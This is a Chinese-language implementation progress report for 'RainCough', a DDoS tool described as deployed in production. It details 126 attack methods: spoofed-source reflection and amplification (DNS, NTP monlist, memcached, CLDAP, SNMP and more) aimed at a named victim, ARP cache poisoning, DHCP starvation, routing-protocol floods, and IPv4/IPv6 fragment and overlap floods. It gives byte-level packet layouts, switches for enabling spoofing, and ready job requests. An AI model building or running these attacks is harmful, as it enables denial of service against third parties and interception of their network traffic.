# RainCough DDoS 扩展实现进度

> 状态：**已部署生产（2026-12-27）并通过验收，随正式更新 v1.0.5 发布**。
> Go/Python 注册表一致，共 **126** 个方法 ID；最终生产远程 Python 节点声明并可用全部126项，面板本地 Go 节点声明125项（主动TLS重协商受标准库限制）。
> 本文保留119→126的研发与预检历史记录；最终部署、验收和回滚以《RainCough-DDoS-生产部署-126.md》《RainCough-DDoS扩展项目完成报告.docx》为准。

## 1. 本轮新增

### 1.1 反射 / 放大（14 个）

| ID | 实际发往反射器的请求 | 默认端口 |
|---|---|---:|
| `dns_amplification` | DNS 查询（qname/qtype 可配） | 53 |
| `ntp_amplification` | NTP mode 7 monlist（44 字节）或 mode 6 READVAR（12 字节） | 123 |
| `ssdp_amplification` | SSDP M-SEARCH，`ssdp.st` / `ssdp.mx` 可配 | 1900 |
| `memcached_amplification` | `stats\r\n` 或 `get <key>\r\n` | 11211 |
| `chargen_amplification` | 最小 CHARGEN UDP 请求 | 19 |
| `qotd_amplification` | 最小 QOTD UDP 请求 | 17 |
| `tftp_amplification` | TFTP RRQ（filename + mode） | 69 |
| `mdns_amplification` | mDNS 查询（默认服务发现 PTR） | 5353 |
| `llmnr_amplification` | LLMNR 查询（默认 wpad A） | 5355 |
| `portmapper_amplification` | RPC Portmapper CALL（默认 PMAPPROC_DUMP） | 111 |
| `cldap_amplification` | CLDAP LDAPv3 SearchRequest（BER，默认根 DSE、objectClass=*） | 389 |
| `snmp_amplification` | SNMPv2c GetBulkRequest（BER，OID/community/max-repetitions 可配） | 161 |
| `netbios_amplification` | NBNS 通配符查询（默认 `*`、NBSTAT 0x21） | 137 |
| `coap_amplification` | CoAP GET 请求（默认 `/.well-known/core` 发现，Uri-Path/Uri-Query） | 5683 |

共同行为：

- `target` 表示被冒用为回包目标的受害地址（仍按 `host:port` 校验）；实际报文只发往 `reflectors`。
- `reflectors` 支持 `IPv4:port`、裸 IPv4（自动补默认端口）、`udp://IPv4:port`；节点启动任务时规范化为 `IPv4:port` 并去重，最多 256 个。
- `spoof_source` 为单个 IPv4；`spoof_range` 为 `/8` 到 `/32` 的 IPv4 CIDR。两者至少提供一个，显式 `spoof_source` 优先。
- 每个报文生成随机源端口，源地址在 `spoof_range` 内随机选择（避开可用网段的网络地址和广播地址）。
- 完整构造 IPv4 头、UDP 头及 IPv4/UDP 校验和，通过 Linux `IPPROTO_RAW` + `IP_HDRINCL` 发送。
- Go 与 Python 都实现；未满足能力时不声明、节点返回 403。
- 校验失败（空反射器、缺少源地址/范围、非法端口/CIDR、CRLF 注入式选项等）返回 400。
- 新增四种协议为真实应用层编码而非任意填充：
  - CLDAP：BER SEQUENCE/messageID/SearchRequest [APPLICATION 3]/scope/deref/filter/attributes 完整编码，支持单 equality filter、`cldap.base_dn`、`cldap.scope`、`cldap.deref`、`cldap.attributes`。
  - SNMP：BER INTEGER/OCTET STRING/OBJECT IDENTIFIER/NULL 编码，GetBulkRequest PDU tag `0xA5`，含 request-id、non-repeaters=0、max-repetitions 和 VarBindList；OID 支持 base-128 子标识，`max_repetitions` 限制 1..1000。
  - NetBIOS：first-level encoding（32 个 `A`..`P` 半字节字符），默认通配符 `*` + 15 个零；也可配置 1..15 字节名称和 suffix，QTYPE 支持 NBSTAT(0x21)/NB(0x20)。
  - CoAP：version 1、CON/NON、GET/POST/PUT/DELETE、Uri-Path option 11、Uri-Query option 15、payload marker `0xFF`，支持 CoAP 扩展长度编码。

### 1.2 二层 / 网络控制面（8 个）

| ID | 帧类型 | 关键行为 |
|---|---|---|
| `arp_flood` | Ethernet + ARP | request/reply 可配；随机本地管理单播源 MAC；目标 IP 取 `target` 的 host 部分 |
| `arp_cache_poison` | Ethernet + ARP 无请求应答 | 向受害主机发送“网关 IP 位于攻击者 MAC”的 ARP reply；可做中间人/缓存投毒测试 |
| `dhcp_starvation` | Ethernet + IPv4 + UDP 68→67 + BOOTP/DHCP | DISCOVER，随机 client MAC，随机 xid，含 Client Identifier 与 Parameter Request List |
| `stp_bpdu_flood` | IEEE 802.3 LLC + STP Configuration BPDU | 目标 `01:80:c2:00:00:00`；root/bridge priority、root MAC 可配 |
| `lldp_flood` | Ethernet II 0x88CC + LLDPDU | Chassis ID、Port ID、TTL、System Name、End TLV；目标 `01:80:c2:00:00:0e` |
| `cdp_flood` | IEEE 802.3 LLC/SNAP 0xAAAA03 + OUI 00000C + PID 2000 + CDP | Device ID / Port ID / Capabilities / Software Version / Platform TLVs；16-bit CDP checksum |
| `vrrp_hsrp_flood` | 同方法支持 VRRPv2 或 HSRPv1 | VRRP：IP 协议 112、TTL 255、虚拟 MAC `00:00:5e:00:01:vrID`；HSRP：UDP 1985、TTL 1、虚拟 MAC `00:00:0c:07:ac:group` |
| `ospf_hello_flood` | Ethernet + IPv4 协议 89 + OSPFv2 Hello | 目的 `224.0.0.5`、TTL 1、Router ID/Area/Mask/Hello/Dead/DR/BDR/Neighbor 可配 |

共同要求与选项：

- `options.l2.interface` 必填，为 Linux 接口名（最长 15 字符）。
- `options.l2.src_mac` 可覆盖接口源 MAC；`arp.sender_mac`、`dhcp.client_mac`、`stp.root_mac` 可固定对应 MAC，否则按方法随机或使用接口 MAC。
- ARP 的 `arp.op` 为 `request` / `reply`，`arp.sender_ip` 可选；未指定时取接口的非链路本地 IPv4。
- `arp_cache_poison`：
  - `l2.dst_mac` 必填，为受害主机真实 Ethernet MAC
  - `arp.gateway_ip` 必填，为被冒充的网关 IPv4
  - 受害 IPv4 取 `arp.victim_ip`，未设置时取 `target` 的 host 部分
  - `arp.spoof_mac` 可指定攻击者/伪造 MAC，未设置时取接口 MAC
  - 构造单播 ARP reply（op=2）：Ethernet dst=victim MAC、src=spoof MAC；ARP sha=spoof MAC、spa=gateway IP、tha=victim MAC、tpa=victim IP
  - gateway_ip 与 victim_ip 相同、缺少目的 MAC、MAC/IP 格式错误均在启动时返回 400
- `cdp_flood`：
  - Ethernet 目的固定 `01:00:0c:cc:cc:cc`
  - 802.3 length 字段为 LLC+SNAP+CDP 长度；LLC DSAP/SSAP=0xAA、control=0x03；SNAP OUI `00:00:0c`、PID `0x2000`
  - CDP version=2，TTL 默认 180，Checksum 在整段 CDP（含 version/TTL/checksum 字段和全部 TLV，计算时校验和字段为 0）上计算并回填
  - TLV 顺序：Device ID(0x0001)、Port ID(0x0003)、Capabilities(0x0004,4字节)、Software Version(0x0005)、Platform(0x0006)
  - 选项：`cdp.device_id`、`cdp.port_id`（默认接口名）、`cdp.software_version`、`cdp.platform`、`cdp.ttl`(1..255)、`cdp.capabilities`(0..4294967295，默认 8)
  - 原方案中 `cdp_lldp_flood` 拆为独立 `lldp_flood` 与 `cdp_flood` 两个方法，便于分别选择协议与参数；未注册 `cdp_lldp_flood` 别名
- `vrrp_hsrp_flood`：
  - `vrrp_hsrp.protocol` 为 `vrrp`（默认）或 `hsrp`
  - **VRRPv2**：
    - Ethernet 目的与默认源均为虚拟 MAC `00:00:5e:00:01:<vrid>`；可用 `vrrp.src_mac` 覆盖源 MAC
    - IPv4 源地址取 `vrrp.source_ip` 或接口主 IPv4；目的 `224.0.0.18`、协议 112、TTL 255
    - VRRP 消息严格按 8 字节固定头 + IPv4 地址列表 + **固定 8 字节 Authentication Data** 编码；无认证时该 8 字节为全零，simple auth 时 set Auth Type=1 并写入零填充密码
    - 选项：`vrrp.vrid`(1..255)、`vrrp.priority`(0..255)、`vrrp.interval`(1..255)、`vrrp.auth`(≤8 字节)、`vrrp.addrs`（最多 16 个 IPv4，未指定时用源 IPv4）、`vrrp.source_ip`、`vrrp.src_mac`
    - 校验和仅覆盖 VRRP 消息；默认两地址/优先级120无认证向量的 checksum 与 Scapy 一致为 `e2f0`，simple auth 向量为 `67a8`
  - **HSRPv1**：
    - Ethernet 目的为 `00:00:0c:07:ac:<group>`，源为 `l2.src_mac` 或接口 MAC
    - IPv4 源取 `hsrp.source_ip` 或接口 IPv4；目的 `224.0.0.2`、UDP 1985→1985、TTL 1，UDP 校验和正确
    - 20 字节 HSRPv1 负载：version=0、opcode、state、hellotime、holdtime、priority、group、reserved、8 字节 auth、virtual IP
    - 选项：`hsrp.group`(1..255)、`hsrp.priority`(0..255)、`hsrp.opcode`(0..2)、`hsrp.state`(0/1/2/4/8/16)、`hsrp.hellotime`(1..255，默认3)、`hsrp.holdtime`(1..255，默认10)、`hsrp.auth`(≤8，默认 cisco)、`hsrp.virtual_ip`（必填 IPv4）、`hsrp.source_ip`
- `ospf_hello_flood`：
  - Ethernet 目的 `01:00:5e:00:00:05`，源为 `l2.src_mac` 或接口 MAC
  - IPv4 目的 `224.0.0.5`、协议 89、TTL 1；源与默认 Router ID 取 `ospf.source_ip`/接口 IPv4，`ospf.router_id` 可覆盖
  - OSPFv2 Header 24 字节 + Hello 20 字节 + 4×邻居列表；version=2、type=1、packet length、Router ID、Area ID、AuType=0、Options=0x02、Hello/Dead Interval、Router Priority、DR/BDR、邻居列表完整编码
  - OSPF 16-bit checksum 在完整 OSPF 负载上计算并回填
  - 选项：`ospf.source_ip`、`ospf.router_id`、`ospf.area_id`（默认 0.0.0.0）、`ospf.network_mask`（默认 255.255.255.0）、`ospf.hello_interval`（1..65535，默认10）、`ospf.dead_interval`（1..65535，默认40）、`ospf.router_priority`（0..255，默认1）、`ospf.designated_router`、`ospf.backup_designated_router`、`ospf.neighbors`（最多 64 个 IPv4）
- `target` 仍为 `host:port`，host 必须是 IPv4；DHCP、STP、LLDP 不使用该端口或目标 IP 作为实际目的地址。
- DHCP/STP/LLDP 的广播或组播目的地址由协议固定；ARP 可用 `l2.dst_mac` 覆盖。
- Linux 通过 `AF_PACKET` / `SOCK_RAW` 发送完整以太网帧；非 Linux 不声明 L2 能力。
- Go/Python 两端帧长、字段、默认值保持一致；短帧补齐到 60 字节。

### 1.3 IPv6 完整头方法（2 个）

| ID | 行为 | 关键选项 |
|---|---|---|
| `ipv6_fragment_flood` | 一次执行构造并发出完整的一组 IPv6 分片；分片共享随机 32-bit Identification，按 8 字节单位递增 offset，前 N-1 片 M=1、最后一片 M=0 | `ipv6.fragment_size`（默认 1232，8..1400 且为 8 的倍数）、`ipv6.fragment_count`（默认 4，1..64）、`ipv6.hop_limit`、`ipv6.source` |
| `ipv6_extension_header_flood` | 构造完整 IPv6 扩展头链，末尾携带校验和正确的 UDP 报文；支持 Hop-by-Hop、Destination Options、Routing 与末尾 atomic Fragment 头 | `ipv6.header_count`（默认 8，1..64）、`ipv6.header_types`（hop/routing/destination/fragment 或数值）、`ipv6.payload_size`、`ipv6.hop_limit`、`ipv6.source` |

实现细节：

- 新增独立能力 `ipv6_raw_hdrincl`：仅在 `RC_DDOS_ENABLE_RAW=1`、具备 `CAP_NET_RAW`、Linux `AF_INET6/SOCK_RAW/IPPROTO_RAW` + `IPV6_HDRINCL(36)` 探测成功时为 true。原有 `ipv6_raw`（ICMPv6 协议 raw socket）保持不变，两种能力不混用。
- IPv6 基础头 40 字节：version 6、payload length、next header、hop limit、16 字节源/目的地址均由程序完整编码。
- `ipv6_fragment_flood` 生成的是一个可按片重组为完整 UDP 数据报的分片组：
  - UDP 长度 = `fragment_size * fragment_count`
  - 源端口随机、目的端口取 `target` 的 port
  - 在整段 UDP 上计算 IPv6 伪首部校验和后再切片
  - 每片 IPv6 next header=44（Fragment），Fragment 头 next header=17（UDP）
- `ipv6_extension_header_flood` 支持默认序列：count=1 时为 `[destination]`，count>1 时为 `[hop, destination... ]`；显式 `header_types` 可按列表循环填充到 header_count。
  - Hop-by-Hop 只能出现在第一个扩展头
  - Fragment 只能位于扩展链最后
  - 每个普通扩展头最小 8 字节，Next Header 链正确串联，最后一段是校验和正确的 UDP
  - Fragment 扩展头为 atomic（offset=0、M=0、随机 Identification）
- 源地址优先级：显式 `ipv6.source` > 按目标路由 `Dial udp6` 选择的本机原生 IPv6 地址；IPv4/IPv4-mapped 地址会被拒绝。
- `target` 必须是 `[literal-ipv6]:port`（或可被 `net.SplitHostPort` 解析的 IPv6 host:port）；不接受 IPv4 目标。
- 一次执行发送 N 个分片时：`requests_sent/requests_ok` 按执行次数统计，`packets_sent` 按实际成功发出的分片数统计，`bytes_sent` 按 IPv6 报文长度累计。
- 参数错误在任务启动时同步返回 400，包括非 8 倍数 fragment_size、总长超过 65535、非法 header_types 顺序、越界 hop_limit/payload_size、IPv4 源/目标等。

### 1.4 反射混合（1 个）

`reflection_multi` 将已实现的 UDP 反射方法按权重组合：

- 分类 `mixed`，`target` 仍为受害 `host:port`，实际发往 `reflectors`。
- `vectors` 为 1..32 个对象：`{"method":"dns_amplification","weight":2,"options":{...}}`
  - `method` 必须属于 14 种 `*_amplification` 之一，不能嵌套 `reflection_multi`
  - `weight <= 0` 视为 1；`weight > 1000000` 返回 400
  - `options` 使用该向量方法的独立选项；未提供时为空对象，不继承顶层 `options`
- **反射器必须带显式端口**（如 `198.51.100.1:53` 或 `udp://198.51.100.1:123`），因为不同反射协议默认端口不同；裸 IPv4 会导致 400。
- 顶层 `spoof_source`/`spoof_range` 是所有向量共享的源地址配置，至少提供一个。
- 每个向量都走独立 `ValidateAmplificationRequest`：包括反射器解析去重、源地址/CIDR 校验、载荷构造与选项校验。
- 执行时按向量顺序和权重做确定性加权轮询：使用第 `attempt` 次执行（从 0 开始）对总权重取模选择向量；同一任务中随执行次数循环。
- 每次执行只发一个所选协议报文；`packets_sent += 1`、`bytes_sent` 为完整 IPv4/UDP 报文长度、`requests_ok` 仅在发送成功后增加。
- 需要 `raw_socket` + `source_spoof`；缺少任一能力不声明并返回 403。

### 1.5 IPv4 分片 / 重叠（3 个）

| ID | 行为 | 默认选项 |
|---|---|---|
| `ip_fragment_flood` | 将完整 UDP 数据报切成 IPv4 分片，校验和先在整段 UDP 上计算 | `ipv4.fragment_size=1480`、`fragment_count=4`、`ttl=64` |
| `tcp_frag_overlap` | 将一个合法 TCP SYN 段切成互相重叠的 IPv4 分片 | `fragment_size=64`、`overlap_bytes=8`、`fragment_count=4`、`ttl=64` |
| `icmp_fragment` | 将带有效 checksum 的 ICMPv4 Echo Request 切成 IPv4 分片 | `fragment_size=1480`、`fragment_count=4`、`ttl=64` |

共同实现：

- 分类 `transport`、target 为 `host:port`、unit `packets`，依赖 `raw_socket + raw_hdrincl`（Linux IP_HDRINCL）。
- 完整构造 IPv4 头：version/IHL=0x45、total length、同一随机 16-bit Identification、flags/fragment offset、TTL、protocol、IPv4 header checksum、源/目的 IPv4。
- `ipv4.source` 可选；未指定时按 `udp4` 路由到目标自动选择本机源 IPv4。
- `ipv4.fragment_size` 必须为 8 的倍数；非重叠方法支持 8..1480，`fragment_count` 1..64，总上层负载不超过 65515。
- 非重叠分片：偏移按 `fragment_size/8` 个 8 字节单位递增，除最后一片外 MF=0x2000；最后一片 offset 正确且 MF=0。
- 一次执行发送整个分片组：`requests_sent/requests_ok` +1，`packets_sent` 为成功的分片数，`bytes_sent` 为 IPv4 分片总字节数。

方法细节：

- `ip_fragment_flood`
  - 上层为完整 UDP：长度 `fragment_size * fragment_count`，随机源端口、目标端口取 target port
  - 在完整 UDP（含伪首部）上计算校验和后，再按 `fragment_size` 切片
  - IP protocol=17；重组后是可直接交付给 UDP socket 的完整数据报（Linux loopback 真实重组测试通过）
- `tcp_frag_overlap`
  - 默认 64 字节 fragment、8 字节 overlap、4 片；要求 `fragment_count >= 2`，overlap 为正的 8 倍数且小于 fragment_size
  - `step = fragment_size - overlap`，第 i 片 offset = `i * step`，负载长度均为 fragment_size，除最后一片外 MF=1
  - 唯一覆盖长度 = `(count-1)*step + fragment_size`，必须不超过 65515
  - 上层 TCP 段包含随机源端口、目标端口、随机 seq、Data Offset=5、SYN、窗口 64240 和合法 TCP checksum；各重叠区域来自同一 TCP 段，字节一致（非冲突覆盖），重组后仍是校验和正确的 TCP SYN 段
  - 各片 offset 均满足 8 字节对齐；重叠总唯一字节数小于各片负载长度之和
- `icmp_fragment`
  - 上层为 ICMPv4 Echo Request：type=8、code=0、随机 identifier/sequence、数据 `x`
  - ICMP checksum 在完整消息上计算后再切片
  - 核协议为 1；Linux loopback 上重组后真实产生 Echo Reply，回复数据长度与内容验证通过

## 2. 能力开关

所有开关默认关闭；只有开关打开且运行时探测成功时，节点才声明对应方法。

| 环境变量 | 控制能力 | 说明 |
|---|---|---|
| `RC_DDOS_ENABLE_RAW=1` | `raw_socket` / `ipv6_raw` | 仍需进程具备 `CAP_NET_RAW` 或 root；未开启时 raw、source-spoof、L2 均不可用 |
| `RC_DDOS_ENABLE_SPOOF=1` | `can_spoof_source` | 还需 raw 可用、Linux 完整 IPv4 头发送（`IP_HDRINCL`） |
| `RC_DDOS_ENABLE_L2=1` | `l2_access` | 还需 raw 可用、Linux `AF_PACKET` 探测成功 |
| `RC_DDOS_ENABLE_RESOURCE=1` | `resource` | 既有资源耗尽方法开关，行为不变 |
| `RC_DDOS_ENABLE_RAW=1` + Linux | `ipv6_raw_hdrincl` | 自动探测 `AF_INET6/IPPROTO_RAW/IPV6_HDRINCL`；非 Linux 或探测失败不声明两个 IPv6 完整头方法 |

`unavailable_methods` 会给出缺失能力及原因，例如 `RC_DDOS_ENABLE_RAW is not enabled`、`RC_DDOS_ENABLE_SPOOF is not enabled`、`RC_DDOS_ENABLE_L2 is not enabled`、或 Linux/raw-socket 要求。

节点状态中的 `caps` 新增原因字段：`raw_socket_reason`、`source_spoof_reason`、`l2_reason`、`ipv6_raw_hdrincl_reason`。Go 的 `DDoSCaps` 与 Python capabilities 均返回这些字段（Go JSON 的既有字段名不变）。

## 3. 请求示例

### 3.1 DNS 反射（仅节点具备 raw+spoof 时可用）

```json
{
  "target": "192.0.2.10:80",
  "method": "dns_amplification",
  "duration_sec": 10,
  "concurrency": 2,
  "rate_pps": 500,
  "reflectors": ["198.51.100.53:53", "198.51.100.54"],
  "spoof_source": "192.0.2.10",
  "options": {
    "dns": {"qname": "example.com", "qtype": "ANY"}
  }
}
```

使用地址段时把 `spoof_source` 换为 `"spoof_range": "192.0.2.0/24"`。

### 3.2 NTP / SSDP / Memcached / TFTP 选项

```json
{"method":"ntp_amplification","options":{"ntp":{"mode":"monlist"}}}
```

```json
{"method":"ssdp_amplification","options":{"ssdp":{"st":"ssdp:all","mx":2}}}
```

```json
{"method":"memcached_amplification","options":{"memcached":{"key":"stats"}}}
```

```json
{"method":"tftp_amplification","options":{"tftp":{"filename":"boot.bin","mode":"octet"}}}
```

以上均需与第 3.1 节相同的 `target` / `reflectors` / 源地址字段组合。

新增四种协议的 `options` 示例：

```json
{"cldap":{"base_dn":"dc=example,dc=com","scope":2,"deref":0,"filter":"(objectClass=*)","attributes":["*"]}}
```

```json
{"snmp":{"community":"public","max_repetitions":50,"oids":["1.3.6.1.2.1"]}}
```

```json
{"netbios":{"name":"*","qtype":"NBSTAT","suffix":0}}
```

```json
{"coap":{"uri":"/.well-known/core","method":"GET","confirmable":true,"payload":""}}
```

它们同样需要 `target` + `reflectors` + `spoof_source`/`spoof_range`，方法 ID 分别为 `cldap_amplification`、`snmp_amplification`、`netbios_amplification`、`coap_amplification`。

### 3.3 ARP 二层示例

```json
{
  "target": "198.51.100.20:9",
  "method": "arp_flood",
  "duration_sec": 10,
  "concurrency": 1,
  "rate_pps": 200,
  "options": {
    "l2": {"interface": "eth0"},
    "arp": {"op": "request"}
  }
}
```

STP/LLDP 示例选项：

```json
{"l2":{"interface":"eth0"},"stp":{"root_priority":4096,"bridge_priority":32768}}
```

```json
{"l2":{"interface":"eth0"},"lldp":{"port_id":"eth0","ttl":120,"system_name":"RainCough"}}
```

ARP 缓存投毒与 CDP 示例：

```json
{
  "target": "192.0.2.50:9",
  "method": "arp_cache_poison",
  "options": {
    "l2": {"interface": "eth0", "dst_mac": "02:00:00:00:00:50"},
    "arp": {"gateway_ip": "192.0.2.1", "spoof_mac": "02:00:00:00:00:99"}
  }
}
```

```json
{
  "target": "192.0.2.50:9",
  "method": "cdp_flood",
  "options": {
    "l2": {"interface": "eth0"},
    "cdp": {"device_id": "RainCough", "port_id": "eth0", "ttl": 180, "capabilities": 8}
  }
}
```

VRRP / HSRP 与 OSPF Hello 示例：

```json
{
  "target": "192.0.2.50:9",
  "method": "vrrp_hsrp_flood",
  "options": {
    "l2": {"interface": "eth0"},
    "vrrp_hsrp": {"protocol": "vrrp"},
    "vrrp": {"vrid": 7, "priority": 120, "interval": 1, "source_ip": "192.0.2.10", "addrs": ["192.0.2.1"]}
  }
}
```

```json
{
  "target": "192.0.2.50:9",
  "method": "vrrp_hsrp_flood",
  "options": {
    "l2": {"interface": "eth0"},
    "vrrp_hsrp": {"protocol": "hsrp"},
    "hsrp": {"group": 5, "priority": 110, "virtual_ip": "192.0.2.1", "source_ip": "192.0.2.20"}
  }
}
```

```json
{
  "target": "192.0.2.50:9",
  "method": "ospf_hello_flood",
  "options": {
    "l2": {"interface": "eth0"},
    "ospf": {
      "source_ip": "192.0.2.30", "router_id": "1.1.1.1", "area_id": "0.0.0.1",
      "network_mask": "255.255.255.0", "hello_interval": 10, "dead_interval": 40,
      "designated_router": "192.0.2.1", "backup_designated_router": "192.0.2.2",
      "neighbors": ["192.0.2.3", "192.0.2.4"]
    }
  }
}
```

### 3.4 IPv6 完整头示例

```json
{
  "target": "[2001:db8::10]:53",
  "method": "ipv6_fragment_flood",
  "duration_sec": 10,
  "concurrency": 1,
  "rate_pps": 100,
  "options": {
    "ipv6": {
      "source": "2001:db8::20",
      "fragment_size": 1232,
      "fragment_count": 4,
      "hop_limit": 64
    }
  }
}
```

```json
{
  "target": "[2001:db8::10]:53",
  "method": "ipv6_extension_header_flood",
  "duration_sec": 10,
  "concurrency": 1,
  "rate_pps": 100,
  "options": {
    "ipv6": {
      "source": "2001:db8::20",
      "header_count": 8,
      "header_types": ["destination", "routing"],
      "payload_size": 64,
      "hop_limit": 64
    }
  }
}
```

示例 `header_types=["destination","routing"]` 循环 8 次得到 `destination,routing,destination,routing,...`，合法。注意：显式列表循环后如果 `hop` 出现在非首位会返回 400；需要 Hop-by-Hop 时可使用 `header_count=4, header_types=["hop","destination","routing","destination"]`（循环结果中 hop 只出现一次），或直接省略 `header_types` 使用默认 `hop + destination...`。

### 3.5 反射混合示例

```json
{
  "target": "192.0.2.10:80",
  "method": "reflection_multi",
  "duration_sec": 10,
  "concurrency": 1,
  "rate_pps": 100,
  "reflectors": ["198.51.100.53:53", "198.51.100.123:123", "198.51.100.161:5683"],
  "spoof_source": "192.0.2.10",
  "vectors": [
    {"method": "dns_amplification", "weight": 2, "options": {"dns": {"qname": "example.com", "qtype": "ANY"}}},
    {"method": "ntp_amplification", "weight": 1, "options": {"ntp": {"mode": "monlist"}}},
    {"method": "coap_amplification", "weight": 1, "options": {"coap": {"uri": "/.well-known/core"}}}
  ]
}
```

注意：该混合会把所有向量发往同一个 `reflectors` 列表；示例中三个不同端口的反射器会各自收到所有协议的请求。若需 DNS 只发往 53、NTP 只发往 123，请拆分为三个独立 `*_amplification` 任务；当前 `reflection_multi` 不提供 per-vector reflector 列表。

### 3.6 IPv4 分片 / 重叠示例

```json
{
  "target": "192.0.2.10:5000",
  "method": "ip_fragment_flood",
  "duration_sec": 10,
  "concurrency": 1,
  "rate_pps": 100,
  "options": {"ipv4": {"source": "192.0.2.20", "fragment_size": 1480, "fragment_count": 4, "ttl": 64}}
}
```

```json
{
  "target": "192.0.2.10:443",
  "method": "tcp_frag_overlap",
  "options": {"ipv4": {"source": "192.0.2.20", "fragment_size": 64, "overlap_bytes": 8, "fragment_count": 4, "ttl": 64}}
}
```

```json
{
  "target": "192.0.2.10:1",
  "method": "icmp_fragment",
  "options": {"ipv4": {"source": "192.0.2.20", "fragment_size": 1480, "fragment_count": 4, "ttl": 64}}
}
```

## 4. 控制面与校验调整

- 面板 `validateDDoSRequest` 不再用面板进程的 `DetectCaps()` 拒绝方法；它按方法注册表校验公共字段及 amplification/L2 专属字段，再由所选节点的 `ddos.methods` 决定是否可调度。因此“面板本机未启用 raw，但远程节点支持 raw”时，仍可向远程节点下发。
- `reflection_multi` 的面板校验直接调用节点同款 `ValidateReflectionMultiRequest`；每向量方法与选项、显式端口、共享源地址都会在下发前检查。
- 本地/远程节点 `POST /node/v1/ddos/jobs` 都会二次校验能力与专属字段；不满足能力返回 403，字段错误返回 400。
- 反射方法统计：`packets_sent` 每个发出的完整 IPv4/UDP 报文 +1，`bytes_sent` 计入完整 IPv4 包长度，`requests_ok` 仅在 raw send 成功后 +1。
- L2 方法统计：`packets_sent` 每个成功发出的 Ethernet 帧 +1，`bytes_sent` 计入帧长度（含 60 字节补齐）。
- 失败时节点 `job.error` 会记录首个发送错误（例如接口无 MAC、无权限、接口不存在），便于定位。

## 5. 验证记录

### 5.1 本机 Windows 构建与单元测试

```text
go test ./internal/ddos ./cmd/raincough ./internal/auth
go build ./...
python -m py_compile cmd/raincough/node_ddos_agent.py
```

全部通过。新增测试覆盖：

- 14 种 amplification 请求的协议字段、默认值、非法选项拒绝。
- CLDAP 默认查询与 Python 共用固定 golden vector；SNMP GetBulk ASN.1 结构逐层解析；NetBIOS first-level 名称编解码；CoAP 扩展长度、query、payload 标志。
- IPv4/UDP 完整头、长度、IPv4 校验和、UDP 伪首部校验和，经 `gopacket` 解包核验。
- 反射器规范化/去重、源地址/源网段校验与随机范围、权限声明门槛。
- ARP request/reply、DHCP DISCOVER（GOPACKET 解包）、STP BPDU、LLDP TLV 解析。
- L2 选项/接口名/MAC/IPv4/STP priority 校验与能力门槛。
- 面板对远程 amplification/L2 请求的校验不再依赖面板本机 raw 能力。
- Go/Python 方法 ID 注册表一致性（109 = 109）。
- Python 新增 `cmd/raincough/test_node_ddos_agent.py`，5 个 unittest 覆盖注册表一致性及四种新协议，执行方式：

```text
python -m unittest discover -s cmd/raincough -p "test_node_ddos_agent.py" -v
```

当前该文件共 24 个 unittest：在原 5 个基础上增加 IPv6 分片重组/校验和、扩展头链、atomic fragment、参数校验与能力门槛，reflection_multi 权重选择、请求校验、能力门槛和终态分支统计，ARP cache poison/CDP 帧构造与参数校验，VRRP/HSRP/OSPF 帧与外部 golden checksum，IPv4 UDP/TCP/ICMP 分片、重叠、重组和参数校验，以及119项参数 schema 嵌入一致性与 HTTP/3 依赖门控。

IPv6 新增 Go 测试：

- 分片 IPv6 头、Fragment 头 offset/M/Identification，按片重组后验证 UDP 长度、端口、载荷与 IPv6 伪首部校验和
- atomic fragment（count=1，M=0）
- 扩展头序列默认值、显式循环、hop/fragment 位置约束
- 扩展链逐字节 Next Header 链、Routing 字段、UDP 长度/校验和
- 末尾 atomic fragment 扩展头
- 非法 fragment_size/count/hop_limit/source/target、header_count/types、payload_size 等同步拒绝
- `ipv6_raw_hdrincl` 与两个方法的声明门槛

`reflection_multi` 新增 Go 测试：

- 权重选择：2/1/0（0 归一为1）按 `a,a,b,c` 循环；负权重归一；空向量与超大权重拒绝
- 反射器显式端口、URL 端口、去重；裸 IPv4 拒绝
- 向量方法必须为 amplification、权重归一、options 原样保留
- 非法嵌套方法、非法向量选项（如 CoAP PATCH）、缺源地址、非法源/CIDR、33 个向量等同步拒绝
- 面板 `validateDDoSRequest` 对合法 mixed 请求的权重/方法规范化，以及裸反射器拒绝
- 能力门槛与 mixed/packets/host_port 元数据

ARP cache poison / CDP 新增 Go 测试：

- ARP poison：目标缺省/覆盖 victim_ip、gateway_ip 必填、gateway 与 victim 不得相同、l2.dst_mac 必填、sender/spoof/dst MAC 格式校验
- CDP：Ethernet 目的、802.3 length、LLC/SNAP 字节、version/TTL、16-bit checksum 余数为 0、TLV 类型/长度/value 完整解析、capabilities 大端值、空 device/零 TTL 拒绝
- CDP 请求参数：ttl 0/256、负数 capabilities、超过 32-bit 的 capabilities、超长字符串拒绝
- L2 能力门槛更新为 6 个方法

VRRP/HSRP/OSPF 新增 Go 测试：

- VRRPv2 头部、地址列表、固定 8 字节认证尾、simple auth、IPv4 协议112/TTL255/目的 224.0.0.18、校验和以及 Scapy golden `e2f0`/`67a8`
- HSRPv1 完整 20 字节负载与 Scapy 比对、Ethernet/虚拟 MAC、UDP 1985、TTL1、IP/UDP 校验和、非法 group/opcode/state/时间/认证长度拒绝
- OSPFv2 Hello 头/Hello Body/邻居列表、checksum 余数0、IP 协议89/TTL1/224.0.0.5、非法间隔/65 邻居拒绝
- 三类请求的能力、参数范围和 IPv4 校验
- L2 能力门槛更新为 8 个方法

IPv4 分片新增 Go 测试：

- UDP：3 个分片完整 IPv4 头、ID/TTL/protocol、MF/offset、header checksum，重组后与完整 UDP 字节一致并校验 UDP 校验和/载荷
- 单分片 atomic（count=1，offset0、MF=0）
- TCP overlap：4 个重叠分片的 offset 字段 `2000/2007/200e/0015`、同一 ID、每片长度、覆盖所有字节、重组结果与原 TCP 段一致，TCP SYN/窗口/checksum 有效
- ICMP：完整 Echo Request 计算 checksum 后切片，重组后 checksum 仍需为0且 type=8
- 请求校验：非8倍数/越界 fragment_size、越界 count、ttl、IPv6 源/目标、overlap=0/过大/非8倍数、过小 fragment_size、count<2、布局总长越界等
- 三种方法元数据、requires `raw_socket + raw_hdrincl`、平台能力门槛

### 5.2 Linux 交叉编译

```text
GOOS=linux GOARCH=amd64 go build ./internal/ddos ./cmd/raincough
GOOS=linux GOARCH=amd64 go test -c -o raincough-ddos-linux.test ./internal/ddos
```

通过。

### 5.3 隔离网络命名空间真实发包

在远程 Linux 主机用 `unshare -Urn` 创建一次性 user+network namespace，只启用其中 `lo`，不触碰宿主接口或生产服务：

```text
RC_DDOS_ENABLE_RAW=1 RC_DDOS_ENABLE_SPOOF=1 RC_DDOS_ENABLE_L2=1 \
RC_DDOS_TEST_RAW_INTEGRATION=1 \
unshare -Urn sh -c 'ip link set lo up; /tmp/raincough-ddos-linux.test ...'
```

